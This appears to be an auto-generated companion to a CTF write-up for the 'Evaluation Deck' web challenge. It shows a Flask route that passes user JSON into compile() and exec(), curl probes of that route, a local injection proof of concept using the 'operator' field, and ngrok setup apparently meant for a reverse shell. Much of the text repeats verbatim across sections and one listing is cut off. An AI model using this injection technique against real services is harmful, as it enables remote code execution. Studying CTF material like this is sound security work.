# Evaluation Deck

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9012464AD9CD5E2`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBoo/Web/Evaluation-Deck/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Web/Evaluation-Deck/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

A powerful demon has sent one of his ghost generals into our world to ruin the fun of Halloween. The ghost can only be defeated by luck. Are you lucky enough to draw the right cards to defeat him and save this Halloween? Difficulty: Easy Overall difficulty for me: Medium In this challenge, we can start a docker instance and download a file:

## Concept

A powerful demon has sent one of his ghost generals into our world to ruin the fun of Halloween. The ghost can only be defeated by luck. Are you lucky enough to draw the right cards to defeat him and save this Halloween? Difficulty: Easy Overall difficulty for me: Medium In this challenge, we can start a docker instance and download a file:

## Objective

Reproduce the documented solution for Evaluation Deck and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

curl, netcat, python, file, wireshark, docker

## Phases

### analysis: Background

A powerful demon has sent one of his ghost generals into our world to ruin the fun of Halloween. The ghost can only be defeated by luck. Are you lucky enough to draw the right cards to defeat him and save this Halloween? Difficulty: Easy Overall difficulty for me: Medium In this challenge, we can start a docker instance and download a file:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Web/Evaluation-Deck]
└─# unzip web_evaluation_deck.zip 
Archive:  web_evaluation_deck.zip
   creating: web_evaluation_deck/
   creating: web_evaluation_deck/challenge/
  inflating: web_evaluation_deck/challenge/run.py  
   creating: web_evaluation_deck/challenge/application/
   creating: web_evaluation_deck/challenge/application/static/
   creating: web_evaluation_deck/challenge/application/static/images/
  inflating: web_evaluation_deck/challenge/application/static/images/card_back.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card15.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card13.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card6.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card14.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card8.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card5.png  
  inflating: web_evaluation_deck/challenge/application/static/images/card12.png  
  inflating: web_evaluation_deck/ch

### flag_recovery: Find the flag

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```py
from flask import Blueprint, render_template, request
from application.util import response

web = Blueprint('web', __name__)
api = Blueprint('api', __name__)

@web.route('/')
def index():
    return render_template('index.html')

@api.route('/get_health', methods=['POST'])
def count():
    if not request.is_json:
        return response('Invalid JSON!'), 400

    data = request.get_json()

    current_health = data.get('current_health')
    attack_power = data.get('attack_power')
    operator = data.get('operator')
    
    if not current_health or not attack_power or not operator:
        return response('All fields are required!'), 400

    result = {}
    try:
        code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
        exec(code, result)
        return response(result.get('result'))
    except:
        return response('Something Went Wrong!'), 500
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}'
{"message":100}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}'
{"message":"Something Went Wrong!"}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# python3 exploit.py
hello
[...]
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# ngrok tcp 9001
[...]
Web Interface                 http://127.0.0.1:4040                                                    
Forwarding                    tcp://0.tcp.ap.ngrok.io:14434 -> localhost:9001                          
                                                                                                       
Connections                   ttl     opn     rt1     rt5     p50     p90

### flag_recovery: Find the flag (command 2)

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```py
web = Blueprint('web', __name__)
api = Blueprint('api', __name__)
###
###
code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
exec(code, result)
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}'
{"message":100}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}'
{"message":"Something Went Wrong!"}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# python3 exploit.py
hello
[...]
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# ngrok tcp 9001
[...]
Web Interface                 http://127.0.0.1:4040                                                    
Forwarding                    tcp://0.tcp.ap.ngrok.io:14434 -> localhost:9001                          
                                                                                                       
Connections                   ttl     opn     rt1     rt5     p50     p90

### flag_recovery: Find the flag (command 3)

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```py
#!/usr/bin/env python3

def count():
	current_health = 0
	operator = ",print('hello'),"
	attack_power = 0

	result = {}

	code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
	exec(code, result)
	
	return result
	
if __name__ == '__main__':
	print(count())
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}'
{"message":100}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}'
{"message":"Something Went Wrong!"}
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# python3 exploit.py
hello
[...]
...
┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application]
└─# ngrok tcp 9001
[...]
Web Interface                 http://127.0.0.1:4040                                                    
Forwarding                    tcp://0.tcp.ap.ngrok.io:14434 -> localhost:9001                          
                                                                                                       
Connections                   ttl     opn     rt1     rt5     p50     p90

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBoo/Web/Evaluation-Deck/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Web/Evaluation-Deck/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
